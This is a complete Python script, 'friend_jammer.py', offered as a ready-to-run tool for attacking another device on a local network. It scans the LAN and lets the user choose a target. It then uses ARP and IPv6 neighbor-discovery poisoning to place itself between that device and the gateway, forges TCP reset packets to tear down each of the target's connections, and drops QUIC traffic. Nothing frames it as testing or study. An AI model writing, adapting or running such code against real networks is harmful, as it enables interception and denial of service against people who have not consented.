#!/usr/bin/env python3
"""
friend_jammer.py — RST flood a device on your LAN (IPv4 + IPv6).

Scans the network, you pick a target, then the script man-in-the-middles
them with ARP poisoning (v4) and ND poisoning (v6), resets all their TCP
connections, and blackholes QUIC (UDP/443) so apps fall back to TCP.

Run with: sudo python3 friend_jammer.py
"""

import socket
import subprocess
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor

from scapy.all import (
    ARP, Ether, IP, IPv6, TCP, UDP, conf, send, sendp, sniff, srp, sr1
)
from scapy.layers.inet6 import ICMPv6ND_NA, ICMPv6NDOptDstLLAddr

# Vendor lookup database — import path varies across Scapy versions/installs.
ManufDB = None
try:
    from scapy.manufdb import ManufDB
except ImportError:
    try:
        from scapy.utils import ManufDB
    except ImportError:
        pass


RUNNING = True
TARGET_IP = None
GW_IP = None
TARGET_MAC = None
GW_MAC = None
MY_MAC = None
GW_V6 = None          # gateway's IPv6 link-local (or None if no IPv6)
V6_ADDRS = set()       # victim's IPv6 addresses we know about
killed_conns = set()   # conns already announced in console


# ---------------------------------------------------------------- discovery

def get_local_ip():
    """Get this machine's LAN IP without touching Scapy's route table."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))  # doesn't actually send anything
        return s.getsockname()[0]
    finally:
        s.close()


def get_gateway_ip():
    """Get the default gateway by parsing the OS routing table."""
    try:
        out = subprocess.check_output(
            ["netstat", "-rn"], universal_newlines=True
        )
        for line in out.splitlines():
            if line.startswith("default"):
                return line.split()[1]
    except Exception:
        pass
    return None


def get_iface():
    """Which interface routes to the internet (e.g. en0)."""
    try:
        out = subprocess.check_output(
            ["route", "get", "8.8.8.8"], universal_newlines=True
        )
        for line in out.splitlines():
            if "interface:" in line:
                return line.split("interface:")[1].strip()
    except Exception:
        pass
    return None


def get_my_mac(iface):
    """Our own MAC, from ifconfig."""
    try:
        out = subprocess.check_output(["ifconfig", iface], universal_newlines=True)
        for line in out.splitlines():
            if "ether" in line:
                return line.split()[1].lower()
    except Exception:
        pass
    return None


def get_ipv6_gateway():
    """Parse the IPv6 default route (e.g. fe80::1%en0)."""
    try:
        out = subprocess.check_output(
            ["netstat", "-rn", "-f", "inet6"], universal_newlines=True
        )
        for line in out.splitlines():
            if line.startswith("default"):
                return line.split()[1].split("%")[0]  # strip %iface
    except Exception:
        pass
    return None


def get_v6_for_mac(mac):
    """Find IPv6 addresses owned by a given MAC via the OS neighbor table."""
    addrs = set()
    try:
        out = subprocess.check_output(["ndp", "-a"], universal_newlines=True)
        for line in out.splitlines():
            fields = line.split()
            if len(fields) < 2:
                continue
            addr = fields[0].split("%")[0]   # e.g. 2001:db8::23%en0
            entry_mac = fields[1].strip("()").lower()
            if entry_mac == mac.lower() and ":" in addr:
                addrs.add(addr.lower())
    except Exception:
        pass
    return addrs


def get_mac(ip):
    """Resolve an IP to a MAC address."""
    pkt = sr1(ARP(op=1, pdst=ip), timeout=2, verbose=0)
    return pkt[ARP].hwsrc if pkt else None


def lookup_hostname(ip):
    """Reverse-DNS a LAN IP (returns None if it has no name)."""
    try:
        return socket.gethostbyaddr(ip)[0]
    except (socket.herror, socket.gaierror):
        return None


def lookup_vendor(mac):
    """Look up the manufacturer of a MAC (e.g. 'Apple, Inc.'), or None."""
    try:
        if ManufDB is not None:
            db = ManufDB()
            return db.get_long(mac) or db.get_short(mac) or None
    except Exception:
        pass
    try:
        if hasattr(conf, "manufdb") and conf.manufdb:
            return conf.manufdb.get_long(mac) or None
    except Exception:
        pass
    return None


def fast_ping(ip):
    """One quick ping via the OS (used to populate the ARP cache)."""
    try:
        subprocess.run(
            ["ping", "-c", "1", "-W", "300", ip],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
    except Exception:
        pass


def read_arp_cache(prefix):
    """Parse `arp -a` for entries in our subnet -> {ip: mac}."""
    hosts = {}
    try:
        out = subprocess.check_output(["arp", "-a"], universal_newlines=True)
    except Exception:
        return hosts
    for line in out.splitlines():
        fields = line.split()
        if len(fields) < 4:
            continue
        ip = fields[1].strip("()")
        mac = fields[3]
        if not ip.startswith(prefix + "."):
            continue
        if mac.count(":") == 5 and mac != "ff:ff:ff:ff:ff:ff":
            hosts[ip] = mac.lower()
    return hosts


def scan_lan(prefix):
    """Find live hosts: ARP sweep + ping sweep, merged with arp cache."""
    found = {}

    print(f"[*] ARP-sweeping {prefix}.1-254 ...")
    try:
        ans, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, pdst=f"{prefix}.1-254"),
            timeout=2, verbose=0,
        )
        for _, rcv in ans:
            found[rcv[ARP].psrc] = rcv[ARP].hwsrc.lower()
    except Exception as e:
        print(f"[!] ARP sweep failed: {e}")

    print(f"[*] Ping-sweeping {prefix}.1-254 ...")
    ips = [f"{prefix}.{i}" for i in range(1, 255)]
    with ThreadPoolExecutor(max_workers=64) as ex:
        list(ex.map(fast_ping, ips))

    for ip, mac in read_arp_cache(prefix).items():
        found.setdefault(ip, mac)
    found.pop(get_local_ip(), None)
    if GW_IP:
        found.pop(GW_IP, None)

    return sorted(found.items(),
                 key=lambda h: tuple(int(p) for p in h[0].split(".")))


def list_targets():
    """Scan the LAN, show a numbered menu, return (ip, mac)."""
    iface_ip = get_local_ip()
    prefix = ".".join(iface_ip.split(".")[:3])

    while True:
        hosts = scan_lan(prefix)

        if not hosts:
            print("\n[-] No hosts found even after ping sweep + ARP cache.")
            if input("[?] Re-scan? [Y/n] ").strip().lower().startswith("n"):
                sys.exit(0)
            continue

        print("\n   #   IP Address       MAC Address        Hostname / Vendor")
        print("   " + "-" * 72)
        for i, (ip, mac) in enumerate(hosts, start=1):
            host = lookup_hostname(ip)
            vendor = lookup_vendor(mac)
            label = " / ".join(x for x in (host, vendor) if x) or "-"
            print(f"   {i:<3} {ip:<15} {mac:<17} {label}")
        print("   0   <rescan>")

        choice = input("\n[?] Select target #: ").strip()

        if choice == "0":
            continue
        if choice.isdigit() and 1 <= int(choice) <= len(hosts):
            return hosts[int(choice) - 1]

        print("[!] Invalid choice, try again.")


# ------------------------------------------------------------------ attack

def arp_spoof_loop():
    """IPv4: tell target and gateway that WE are the other one."""
    while RUNNING:
        try:
            sendp(Ether(dst=TARGET_MAC) /
                  ARP(op=2, pdst=TARGET_IP, hwdst=TARGET_MAC, psrc=GW_IP),
                  verbose=0)
            sendp(Ether(dst=GW_MAC) /
                  ARP(op=2, pdst=GW_IP, hwdst=GW_MAC, psrc=TARGET_IP),
                  verbose=0)
        except Exception as e:
            print(f"[!] ARP spoof error: {e}")
        time.sleep(2)


def nd_spoof_loop():
    """IPv6: poison neighbor discovery between victim and gateway.

    Victim learns: 'gateway's IPv6 lives at OUR mac.'
    Gateway learns: 'victim's IPv6 lives at OUR mac.'
    Also keeps collecting the victim's IPv6 addresses from ndp -a.
    """
    while RUNNING:
        try:
            if not GW_V6:
                time.sleep(2)
                continue
            # refresh which v6 addrs the victim currently uses
            global V6_ADDRS
            V6_ADDRS = get_v6_for_mac(TARGET_MAC)

            for v6 in list(V6_ADDRS):
                # Tell the victim we are the gateway
                sendp(Ether(dst=TARGET_MAC) /
                      IPv6(src=GW_V6, dst=v6) /
                      ICMPv6ND_NA(tgt=GW_V6, R=1, S=1, O=1) /
                      ICMPv6NDOptDstLLAddr(lladdr=MY_MAC),
                      verbose=0)
                # Tell the gateway we are the victim
                sendp(Ether(dst=GW_MAC) /
                      IPv6(src=v6, dst=GW_V6) /
                      ICMPv6ND_NA(tgt=v6, R=0, S=1, O=1) /
                      ICMPv6NDOptDstLLAddr(lladdr=MY_MAC),
                      verbose=0)
        except Exception as e:
            print(f"[!] ND spoof error: {e}")
        time.sleep(3)


def send_rst4(src_ip, dst_ip, sport, dport, seq):
    """IPv4 forged RST with explicit next-hop MAC."""
    dmac = TARGET_MAC if dst_ip == TARGET_IP else GW_MAC
    sendp(Ether(dst=dmac) /
          IP(src=src_ip, dst=dst_ip) /
          TCP(sport=sport, dport=dport, flags="R", seq=seq, window=0),
          verbose=0)


def send_rst6(src_ip, dst_ip, sport, dport, seq):
    """IPv6 forged RST with explicit next-hop MAC."""
    dmac = TARGET_MAC if dst_ip in V6_ADDRS else GW_MAC
    sendp(Ether(dst=dmac) /
          IPv6(src=src_ip, dst=dst_ip) /
          TCP(sport=sport, dport=dport, flags="R", seq=seq, window=0),
          verbose=0)


def forward(pkt):
    """Forward a captured packet through the MITM with correct next-hop MAC."""
    eth = pkt[Ether].copy()
    if (IP in pkt and pkt[IP].src == TARGET_IP) or \
       (IPv6 in pkt and pkt[IPv6].src in V6_ADDRS):
        eth.dst = GW_MAC        # victim -> internet
    else:
        eth.dst = TARGET_MAC    # internet -> victim
    sendp(eth, verbose=0)


def is_quic(pkt_l4):
    """QUIC / HTTP-3 runs on UDP 443 in both directions."""
    return (UDP in pkt_l4 and
            (pkt_l4[UDP].sport == 443 or pkt_l4[UDP].dport == 443))


def reset_handler(pkt):
    """The MITM: forward, and kill TCP both for v4 and v6."""
    if Ether not in pkt:
        return
    # Only process packets addressed to US (the MITM). This also stops us
    # from re-sniffing (and re-forwarding) our own transmissions.
    if MY_MAC and pkt[Ether].dst.lower() != MY_MAC:
        return

    # ---- IPv6 path ----
    if IPv6 in pkt:
        v6 = pkt[IPv6]
        if v6.src not in V6_ADDRS and v6.dst not in V6_ADDRS:
            return
        if is_quic(pkt):
            return                          # blackhole QUIC
        if TCP not in pkt:
            forward(pkt)                   # pass ICMPv6/DNS/etc.
            return
        tcp = pkt[TCP]
        if tcp.flags.R or not tcp.flags.A:
            return
        forward(pkt)
        send_rst6(v6.src, v6.dst, tcp.sport, tcp.dport, tcp.seq)
        send_rst6(v6.dst, v6.src, tcp.dport, tcp.sport, tcp.ack)
        key = ("v6", v6.src, tcp.sport, v6.dst, tcp.dport)
        if key not in killed_conns:
            killed_conns.add(key)
            print(f"[x] RST6 {v6.src}:{tcp.sport} -> {v6.dst}:{tcp.dport}")
        return

    # ---- IPv4 path ----
    if IP not in pkt:
        return
    ip = pkt[IP]
    if ip.src != TARGET_IP and ip.dst != TARGET_IP:
        return
    if is_quic(pkt):
        return
    if TCP not in pkt:
        forward(pkt)                       # pass DNS/ICMP/etc.
        return
    tcp = pkt[TCP]
    if tcp.flags.R or not tcp.flags.A:
        return

    forward(pkt)
    send_rst4(ip.src, ip.dst, tcp.sport, tcp.dport, tcp.seq)
    send_rst4(ip.dst, ip.src, tcp.dport, tcp.sport, tcp.ack)
    key = ("v4", ip.src, tcp.sport, ip.dst, tcp.dport)
    if key not in killed_conns:
        killed_conns.add(key)
        print(f"[x] RST {ip.src}:{tcp.sport} -> {ip.dst}:{tcp.dport}")


def restore_arp():
    """Re-associate target and gateway with each other's real MACs."""
    print("\n[*] Restoring network...")
    try:
        sendp(Ether(dst="ff:ff:ff:ff:ff:ff") /
              ARP(op=2, pdst=TARGET_IP, psrc=GW_IP, hwsrc=GW_MAC),
              count=5, verbose=0)
        sendp(Ether(dst="ff:ff:ff:ff:ff:ff") /
              ARP(op=2, pdst=GW_IP, psrc=TARGET_IP, hwsrc=TARGET_MAC),
              count=5, verbose=0)
        if GW_V6:
            for v6 in list(V6_ADDRS):
                sendp(Ether(dst="ff:ff:ff:ff:ff:ff") /
                      IPv6(src=GW_V6, dst=v6) /
                      ICMPv6ND_NA(tgt=GW_V6, R=1, S=0, O=1) /
                      ICMPv6NDOptDstLLAddr(lladdr=GW_MAC),
                      count=5, verbose=0)
                sendp(Ether(dst="ff:ff:ff:ff:ff:ff") /
                      IPv6(src=v6, dst=GW_V6) /
                      ICMPv6ND_NA(tgt=v6, R=0, S=0, O=1) /
                      ICMPv6NDOptDstLLAddr(lladdr=TARGET_MAC),
                      count=5, verbose=0)
    except Exception:
        pass


# -------------------------------------------------------------------- main

def main():
    global TARGET_IP, GW_IP, TARGET_MAC, GW_MAC, MY_MAC, GW_V6

    conf.verb = 0

    iface = get_iface()
    if iface:
        MY_MAC = get_my_mac(iface)
        print(f"[*] Interface: {iface} ({MY_MAC or 'MAC unknown'})")
        if MY_MAC:
            conf.iface = iface

    GW_IP = get_gateway_ip()
    if not GW_IP:
        sys.exit("[-] Couldn't determine default gateway.")
    GW_MAC = get_mac(GW_IP)
    if not GW_MAC:
        sys.exit(f"[-] Couldn't resolve gateway MAC for {GW_IP}.")
    print(f"[*] Gateway: {GW_IP} ({GW_MAC})")

    GW_V6 = get_ipv6_gateway()
    if GW_V6:
        print(f"[*] IPv6 gateway: {GW_V6} (ND poisoning enabled)")
    else:
        print("[*] No IPv6 gateway found (IPv4 attack only)")

    target_ip, target_mac = list_targets()
    TARGET_IP = target_ip
    TARGET_MAC = target_mac
    print(f"[*] Target:  {TARGET_IP} ({TARGET_MAC})")

    print("[*] Spoofing + RST-flooding. Ctrl+C to stop.\n")

    spoofers = [
        threading.Thread(target=arp_spoof_loop, daemon=True),
    ]
    if GW_V6:
        spoofers.append(threading.Thread(target=nd_spoof_loop, daemon=True))
    for t in spoofers:
        t.start()

    try:
        # NOTE: no BPF filter — this Scapy install can't compile libpcap
        # filters. Filtering happens in reset_handler (Python-side).
        sniff(prn=reset_handler, store=0)
    except KeyboardInterrupt:
        pass
    finally:
        restore_arp()
        print("[+] Done. Their internet should recover in a few seconds.")


if __name__ == "__main__":
    main()
